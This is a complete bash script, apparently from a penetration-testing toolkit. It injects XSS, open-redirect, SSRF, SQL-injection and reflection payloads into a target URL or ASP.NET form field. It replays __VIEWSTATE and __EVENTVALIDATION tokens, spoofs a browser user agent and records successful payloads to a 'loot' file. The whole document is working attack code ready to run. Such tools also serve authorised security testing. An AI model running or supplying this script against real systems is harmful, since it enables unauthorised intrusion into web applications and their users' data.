#!/usr/bin/env bash
# inject.sh <url> <xss|redir|ssrf|sqli|refl> [-r] [-P field] [--limit N]
set -u; cd "$(dirname "$0")/.." || exit 1
U=${1:?url}; T=${2:?tipe}; shift 2
RAW=0; LIM=12; FIELD=""
while [ $# -gt 0 ]; do case "$1" in -r) RAW=1;; -P) FIELD=$2; shift;; --limit) LIM=$2; shift;; esac; shift; done
L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"; F=$L/$(date +%H%M%S)-inj-$T.txt; : > "$F"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
enc(){ local s=$1; if [ "$RAW" -eq 1 ]; then s=${s// /%20}; printf '%s' "$s"; else python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$s"; fi; }
J=$L/inj.jar; VS=""; EV=""; VG=""
if [ -n "$FIELD" ]; then
  PG=$(curl -sk --globoff -m 20 -A "$UA" -c "$J" "$U")
  VS=$(printf '%s' "$PG" | grep -oE '__VIEWSTATE" value="[^"]*' | head -1 | sed 's/.*value="//')
  VG=$(printf '%s' "$PG" | grep -oE '__VIEWSTATEGENERATOR" value="[^"]*' | head -1 | sed 's/.*value="//')
  EV=$(printf '%s' "$PG" | grep -oE '__EVENTVALIDATION" value="[^"]*' | head -1 | sed 's/.*value="//')
  echo "POST field=$FIELD viewstate=${#VS}B eventvalidation=${#EV}B"
  curl -sk --globoff -m 25 -A "$UA" -b "$J" -X POST --data-urlencode "${FIELD}=dummy" \
    --data-urlencode "__VIEWSTATE=$VS" --data-urlencode "__VIEWSTATEGENERATOR=$VG" \
    --data-urlencode "__EVENTVALIDATION=$EV" -w '\nBASE:%{http_code}' "$U" -o /tmp/.base > /tmp/.bcode
  BASE=$(sed 's/BASE://' /tmp/.bcode); echo "baseline: $BASE"
fi
n=0
while IFS= read -r P; do
  [ -z "$P" ] && continue; n=$((n+1)); [ "$n" -gt "$LIM" ] && break
  E=$(enc "$P")
  if [ -n "$FIELD" ]; then
    R=$(curl -sk --globoff -m 25 -A "$UA" -b "$J" -X POST --data-urlencode "${FIELD}=$P" \
      --data-urlencode "__VIEWSTATE=$VS" --data-urlencode "__VIEWSTATEGENERATOR=$VG" \
      --data-urlencode "__EVENTVALIDATION=$EV" -w '\n%{http_code}' "$U")
  else
    R=$(curl -sk --globoff -m 20 -A "$UA" -w '\n%{http_code}' "${U//FUZZ/$E}")
  fi
  C=${R##*$'\n'}; B=${R%$'\n'*}
  if printf '%s' "$B" | grep -qF -- "$P"; then M=RAW
  elif printf '%s' "$B" | grep -qF -- "$E"; then M=ENC
  elif [ -n "$FIELD" ] && [ "$C" != "$BASE" ]; then M=BEDA
  else M=-; fi
  printf '%-4s %-4s %s\n' "$M" "$C" "$P" | tee -a "$F"
  case "$M" in RAW|BEDA) printf '%s\n' "$E" >> "$F.hit" ;; esac
done < "scripts/payloads/$T.txt"
echo "hit: $F.hit"
